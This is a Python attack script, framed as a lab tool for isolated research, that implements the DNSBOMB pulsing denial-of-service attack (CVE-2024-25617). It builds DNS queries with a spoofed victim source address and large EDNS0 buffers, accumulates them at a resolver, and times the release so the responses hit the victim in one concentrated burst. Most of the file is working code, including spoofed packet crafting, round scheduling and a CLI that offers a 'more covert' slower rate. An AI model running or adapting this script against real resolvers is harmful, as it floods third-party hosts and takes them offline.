#!/usr/bin/env python3
"""
dnsbomb.py — DNSBOMB Lab Attack Script
=======================================
Implements the three-phase DNSBOMB (CVE-2024-25617) pulsing DoS
attack in a controlled Docker lab environment.

FOR AUTHORIZED RESEARCH AND EDUCATION ONLY.
Do not use outside this isolated lab network.

Architecture assumptions:
  Attacker  : 172.30.0.2  (this machine)
  Reflector : 172.30.0.3  (Unbound resolver)
  Target    : 172.30.0.4  (victim — we spoof this as query source)

Attack phases (Kamehameha analogy from the paper):
  ① Ka-me  : Accumulate — send N queries at low rate, spoofing
              target IP, exploiting the resolver's 10-second
              query timeout to hold them all pending.
  ② Ha-me  : Amplify    — each query maps to a large EDNS0
              response (up to 4096 B) via query aggregation.
  ③ HA!!!  : Concentrate — when the delay nameserver releases
              its held response, the resolver fast-returns ALL
              N queued responses simultaneously to the target.
"""

import argparse
import random
import socket
import string
import struct
import sys
import time
import logging
from typing import List

# ── Dependency check ──────────────────────────────────────────────
try:
    from scapy.all import (
        IP, UDP, DNS, DNSQR, DNSRR, send, conf, Raw
    )
    from scapy.layers.dns import DNSRR
    USE_SCAPY = True
except ImportError:
    USE_SCAPY = False
    import socket as _socket

try:
    import dns.message
    import dns.query
    import dns.rdatatype
    HAS_DNSPYTHON = True
except ImportError:
    HAS_DNSPYTHON = False
# ──────────────────────────────────────────────────────────────────

logging.basicConfig(
    level=logging.INFO,
    format="[%(asctime)s] %(levelname)s — %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("dnsbomb")

# ══════════════════════════════════════════════════════════════════
# Configuration
# ══════════════════════════════════════════════════════════════════

REFLECTOR_IP   = "172.30.0.3"   # Unbound resolver
REFLECTOR_PORT = 53
TARGET_IP      = "172.30.0.4"   # Victim (spoofed source)
ZONE           = "bomb.lab."    # Controlled zone on the reflector

# Attack parameters (tunable via CLI)
DEFAULT_N_QUERIES  = 500        # Number of queries to accumulate
DEFAULT_RATE_QPS   = 50         # Queries per second (low-rate)
DEFAULT_EDNS0_SIZE = 4096       # Max EDNS0 payload size
DEFAULT_ROUNDS     = 3          # Number of bomb cycles to run
DEFAULT_ROUND_GAP  = 12         # Seconds between rounds (> timeout)

# ══════════════════════════════════════════════════════════════════
# Utility Functions
# ══════════════════════════════════════════════════════════════════

def random_subdomain(length: int = 8) -> str:
    """
    Generate a random subdomain label.

    The paper notes: "attackers should utilize a random subdomain
    to circumvent the effect of caching and guarantee that the
    query arrives at the nameserver."

    This ensures every new round bypasses the resolver's cache
    and forces a fresh upstream resolution — re-triggering the
    accumulation window.
    """
    chars = string.ascii_lowercase + string.digits
    return "".join(random.choices(chars, k=length))

def build_dns_query_raw(domain: str,
                        txid: int,
                        edns0_size: int = 4096) -> bytes:
    """
    Build a raw DNS query packet (wire format) with EDNS0 option.

    The EDNS0 option signals to the resolver that the client can
    accept responses up to `edns0_size` bytes. This is the
    amplification vector — a ~100B query yields a ~4096B response.

    Structure:
      Header  : 12 bytes (TXID, flags, counts)
      Question: variable (domain + qtype + qclass)
      OPT RR  : 11 bytes (EDNS0 pseudo-record)
    """
    # Header
    txid_bytes = struct.pack("!H", txid & 0xFFFF)
    flags      = struct.pack("!H", 0x0100)   # RD=1, standard query
    qdcount    = struct.pack("!H", 1)         # 1 question
    ancount    = struct.pack("!H", 0)
    nscount    = struct.pack("!H", 0)
    arcount    = struct.pack("!H", 1)         # 1 additional (OPT)
    header = txid_bytes + flags + qdcount + ancount + nscount + arcount

    # Question section — encode domain name
    qname = b""
    for label in domain.rstrip(".").split("."):
        encoded = label.encode()
        qname += bytes([len(encoded)]) + encoded
    qname += b"\x00"                          # root label
    qtype  = struct.pack("!H", 1)             # A record
    qclass = struct.pack("!H", 1)             # IN
    question = qname + qtype + qclass

    # OPT RR (EDNS0 — RFC 6891)
    # Name=root(0), Type=OPT(41), Class=payload_size, TTL=0, RDLEN=0
    opt_name    = b"\x00"
    opt_type    = struct.pack("!H", 41)
    opt_class   = struct.pack("!H", edns0_size)  # UDP payload size
    opt_ttl     = struct.pack("!I", 0)
    opt_rdlen   = struct.pack("!H", 0)
    opt_rr = opt_name + opt_type + opt_class + opt_ttl + opt_rdlen

    return header + question + opt_rr

def compute_amplification_factor(n_queries: int,
                                 query_size: int,
                                 response_size: int,
                                 timeout_s: float,
                                 burst_window_s: float) -> dict:
    """
    Compute the theoretical DNSBOMB amplification metrics.

    From the paper (Section 4.4):
      PCE = PV / PA       (packet number concentration efficiency)
      SCE = SV / SA       (packet size concentration efficiency)
      TCE = TA / TV       (time concentration efficiency)
      BAF = PCE * SCE * TCE  (bandwidth amplification factor)

    Where:
      PA = # accumulated queries (attacker side)
      SA = size of each query
      PV = # concentrated responses (victim side) ≈ PA
      SV = size of each response
      TA = accumulation time window (timeout)
      TV = burst window duration
    """
    PCE = n_queries / n_queries          # ≈ 1.0 (each query → 1 response)
    SCE = response_size / query_size
    TCE = timeout_s / burst_window_s
    BAF = PCE * SCE * TCE

    attacker_bw_kbps  = (n_queries * query_size * 8) / (timeout_s * 1000)
    victim_bw_mbps    = (n_queries * response_size * 8) / (burst_window_s * 1_000_000)

    return {
        "PCE": round(PCE, 2),
        "SCE": round(SCE, 1),
        "TCE": round(TCE, 1),
        "BAF": round(BAF, 1),
        "attacker_bw_kbps": round(attacker_bw_kbps, 1),
        "victim_bw_mbps":   round(victim_bw_mbps, 2),
    }

# ══════════════════════════════════════════════════════════════════
# Phase ①  Ka-me — ACCUMULATE
# ══════════════════════════════════════════════════════════════════

def phase_accumulate_scapy(subdomain: str,
                           n_queries: int,
                           rate_qps: int,
                           edns0_size: int) -> List[int]:
    """
    Send N DNS queries to the Reflector with the Target IP spoofed
    as the source address, using Scapy for raw packet crafting.

    Key properties:
    - Each query uses a UNIQUE source port so the resolver treats
      them as N distinct clients (all getting a response).
    - Same domain name forces query aggregation: the resolver only
      sends ONE upstream query to the nameserver regardless of N.
    - Low rate (rate_qps) keeps attacker-side bandwidth minimal.

    Returns list of TXIDs used (for correlation if needed).
    """
    conf.verb = 0
    domain    = f"{subdomain}.{ZONE}"
    interval  = 1.0 / rate_qps
    txids     = []

    log.info(f"  [Ka-me] Sending {n_queries} queries for '{domain}'")
    log.info(f"  [Ka-me] Rate: {rate_qps} QPS | "
             f"EDNS0: {edns0_size}B | Spoofed src: {TARGET_IP}")
    log.info(f"  [Ka-me] Estimated accumulation time: "
             f"{n_queries/rate_qps:.1f}s")

    for i in range(n_queries):
        txid    = random.randint(1, 65535)
        sport   = random.randint(1024, 65535)
        txids.append(txid)

        # Craft the spoofed packet:
        #   IP src = TARGET (victim) — this is what the reflector
        #            will send its response to
        #   IP dst = REFLECTOR
        pkt = (
            IP(src=TARGET_IP, dst=REFLECTOR_IP) /
            UDP(sport=sport, dport=REFLECTOR_PORT) /
            DNS(
                id=txid,
                rd=1,
                qd=DNSQR(qname=domain, qtype="A"),
                ar=DNSRR(
                    rrname=b"\x00",
                    type=41,
                    rclass=edns0_size,
                    ttl=0,
                    rdata=b""
                )
            )
        )

        send(pkt, verbose=False)

        if (i + 1) % 50 == 0:
            log.info(f"  [Ka-me] {i+1}/{n_queries} queries sent ...")

        time.sleep(interval)

    log.info(f"  [Ka-me] Accumulation complete: "
             f"{n_queries} queries sent over "
             f"{n_queries/rate_qps:.1f}s")
    return txids

def phase_accumulate_raw(subdomain: str,
                         n_queries: int,
                         rate_qps: int,
                         edns0_size: int) -> None:
    """
    Fallback accumulation using raw sockets (no Scapy).
    NOTE: Cannot spoof source IP without Scapy / CAP_NET_RAW.
    Sends from actual attacker IP — useful for observing
    aggregation behaviour without the reflection component.
    """
    domain   = f"{subdomain}.{ZONE}"
    interval = 1.0 / rate_qps

    log.warning("  [Ka-me] Scapy unavailable — using raw socket "
                "(no IP spoofing; reflection will return to attacker)")

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(0.01)

    for i in range(n_queries):
        txid  = random.randint(1, 65535)
        query = build_dns_query_raw(domain, txid, edns0_size)
        try:
            sock.sendto(query, (REFLECTOR_IP, REFLECTOR_PORT))
        except Exception:
            pass
        time.sleep(interval)

        if (i + 1) % 50 == 0:
            log.info(f"  [Ka-me] {i+1}/{n_queries} queries sent ...")

    sock.close()

# ══════════════════════════════════════════════════════════════════
# Phase ②  Ha-me — AMPLIFY (observational — handled by reflector)
# ══════════════════════════════════════════════════════════════════

def phase_amplify_info(n_queries: int, edns0_size: int) -> None:
    """
    The amplification phase is handled automatically by Unbound's
    query aggregation mechanism — this function just logs what
    is happening inside the reflector.

    From the paper: "since only one query is delivered to the
    nameserver, the chances of a TXID matching one malicious
    response significantly decrease. After obtaining a response
    from the nameserver, the resolver will process all queries
    by returning equal corresponding responses to the client."

    Observable: `docker logs dnsbomb-reflector` will show that
    despite N client queries, only ~1–9 queries reach the
    nameserver_delay.py process.
    """
    log.info(f"  [Ha-me] Query aggregation active in Unbound:")
    log.info(f"          {n_queries} client queries collapsed → "
             f"~1 upstream query to nameserver")
    log.info(f"          Response size per client: up to {edns0_size}B")
    log.info(f"          Nameserver delay holds response for ~8.5s ...")
    log.info(f"          Total queued response data: "
             f"~{n_queries * edns0_size / 1024 / 1024:.2f} MB")

# ══════════════════════════════════════════════════════════════════
# Phase ③  HA!!! — CONCENTRATE (observational)
# ══════════════════════════════════════════════════════════════════

def phase_concentrate_wait(timeout_s: float) -> None:
    """
    Wait for the concentration event.

    The paper: "by delicately holding the response until nearing
    timeout in our own nameserver, we can manipulate resolvers
    to simultaneously return all responses corresponding to each
    query ... all responses will be concentrated and then sent
    to the target server in a short amount of time."

    The burst will be visible in tcpdump on the target container
    as a sudden spike from ~0 to hundreds of Mb/s, lasting
    approximately 10–50ms.
    """
    log.info(f"  [HA!!!] Waiting for concentration event ...")
    log.info(f"          (Nameserver will release after ~8.5s hold)")
    log.info(f"          Monitoring: run `tcpdump` on target NOW")

    # Countdown
    for remaining in range(int(timeout_s), 0, -1):
        log.info(f"          Burst expected in ~{remaining}s ...")
        time.sleep(1)

    log.info("  [HA!!!] *** PULSE BURST RELEASED ***")
    log.info("          Check tcpdump output on target container!")

# ══════════════════════════════════════════════════════════════════
# Main Orchestrator
# ══════════════════════════════════════════════════════════════════

def run_attack(n_queries: int,
               rate_qps: int,
               edns0_size: int,
               rounds: int,
               round_gap: int) -> None:

    log.info("=" * 60)
    log.info("  DNSBOMB Lab Attack Script")
    log.info("  CVE-2024-25617 | Isolated Research Environment")
    log.info("=" * 60)
    log.info(f"  Reflector : {REFLECTOR_IP}:{REFLECTOR_PORT}")
    log.info(f"  Target    : {TARGET_IP} (spoofed source)")
    log.info(f"  Queries/round : {n_queries}")
    log.info(f"  Rate          : {rate_qps} QPS")
    log.info(f"  EDNS0 size    : {edns0_size} B")
    log.info(f"  Rounds        : {rounds}")
    log.info("=" * 60)

    # Pre-compute amplification metrics
    QUERY_SIZE    = 80   # approximate bytes per DNS query
    BURST_WINDOW  = 0.05 # 50ms — typical Unbound fast-returning
    TIMEOUT_S     = 10.0

    metrics = compute_amplification_factor(
        n_queries, QUERY_SIZE, edns0_size,
        TIMEOUT_S, BURST_WINDOW
    )

    log.info("Theoretical amplification metrics:")
    log.info(f"  PCE (packet concentration)  : {metrics['PCE']}x")
    log.info(f"  SCE (size amplification)    : {metrics['SCE']}x  "
             f"({QUERY_SIZE}B query → {edns0_size}B response)")
    log.info(f"  TCE (time concentration)    : {metrics['TCE']}x  "
             f"({TIMEOUT_S}s window → {BURST_WINDOW*1000:.0f}ms burst)")
    log.info(f"  BAF (bandwidth amp. factor) : {metrics['BAF']}x")
    log.info(f"  Attacker-side bandwidth     : "
             f"~{metrics['attacker_bw_kbps']} Kb/s")
    log.info(f"  Victim-side burst bandwidth : "
             f"~{metrics['victim_bw_mbps']} Mb/s (theoretical)")
    log.info("=" * 60)

    for round_num in range(1, rounds + 1):
        log.info(f"\n{'─'*60}")
        log.info(f"  ROUND {round_num}/{rounds}")
        log.info(f"{'─'*60}")

        # Use fresh subdomain each round to bypass cache
        subdomain = random_subdomain()
        log.info(f"  Subdomain: {subdomain}.{ZONE}")

        # ── Phase ① Ka-me ───────────────────────────────────────
        log.info("\n  ① Ka-me — ACCUMULATION PHASE")
        if USE_SCAPY:
            phase_accumulate_scapy(
                subdomain, n_queries, rate_qps, edns0_size
            )
        else:
            phase_accumulate_raw(
                subdomain, n_queries, rate_qps, edns0_size
            )

        # ── Phase ② Ha-me ───────────────────────────────────────
        log.info("\n  ② Ha-me — AMPLIFICATION PHASE (passive)")
        phase_amplify_info(n_queries, edns0_size)

        # ── Phase ③ HA!!! ────────────────────────────────────────
        log.info("\n  ③ HA!!! — CONCENTRATION PHASE (waiting for burst)")
        # Remaining time until nameserver releases (~8.5s hold)
        already_spent = n_queries / rate_qps
        wait_remaining = max(0, 8.5 - already_spent + 1.0)
        phase_concentrate_wait(wait_remaining)

        if round_num < rounds:
            log.info(f"\n  Waiting {round_gap}s before next round "
                     f"(resolver timeout must fully expire) ...")
            time.sleep(round_gap)

    log.info("\n" + "=" * 60)
    log.info("  Attack sequence complete.")
    log.info("  Review tcpdump captures on the target container.")
    log.info("=" * 60)

# ══════════════════════════════════════════════════════════════════
# CLI Entry Point
# ══════════════════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(
        description="DNSBOMB Lab Script — Authorized Research Only",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Default run (500 queries, 3 rounds)
  python3 dnsbomb.py

  # Increase query count and use fewer rounds
  python3 dnsbomb.py --queries 1000 --rounds 1

  # Slower accumulation rate (more covert)
  python3 dnsbomb.py --queries 200 --rate 10

  # Show amplification metrics only (dry run)
  python3 dnsbomb.py --dry-run
        """
    )
    parser.add_argument("--queries",  type=int,
                        default=DEFAULT_N_QUERIES,
                        help=f"Queries per round (default: {DEFAULT_N_QUERIES})")
    parser.add_argument("--rate",     type=int,
                        default=DEFAULT_RATE_QPS,
                        help=f"Query rate in QPS (default: {DEFAULT_RATE_QPS})")
    parser.add_argument("--edns0",    type=int,
                        default=DEFAULT_EDNS0_SIZE,
                        help=f"EDNS0 buffer size (default: {DEFAULT_EDNS0_SIZE})")
    parser.add_argument("--rounds",   type=int,
                        default=DEFAULT_ROUNDS,
                        help=f"Number of bomb cycles (default: {DEFAULT_ROUNDS})")
    parser.add_argument("--gap",      type=int,
                        default=DEFAULT_ROUND_GAP,
                        help=f"Seconds between rounds (default: {DEFAULT_ROUND_GAP})")
    parser.add_argument("--dry-run",  action="store_true",
                        help="Print metrics only, do not send packets")

    args = parser.parse_args()

    if args.dry_run:
        metrics = compute_amplification_factor(
            args.queries, 80, args.edns0, 10.0, 0.05
        )
        print("\n=== DNSBOMB Theoretical Metrics (dry run) ===")
        for k, v in metrics.items():
            print(f"  {k:25s}: {v}")
        sys.exit(0)

    if not USE_SCAPY:
        log.warning("Scapy not available — IP spoofing disabled.")
        log.warning("Install with: pip3 install scapy")

    run_attack(
        n_queries  = args.queries,
        rate_qps   = args.rate,
        edns0_size = args.edns0,
        rounds     = args.rounds,
        round_gap  = args.gap,
    )

if __name__ == "__main__":
    main()
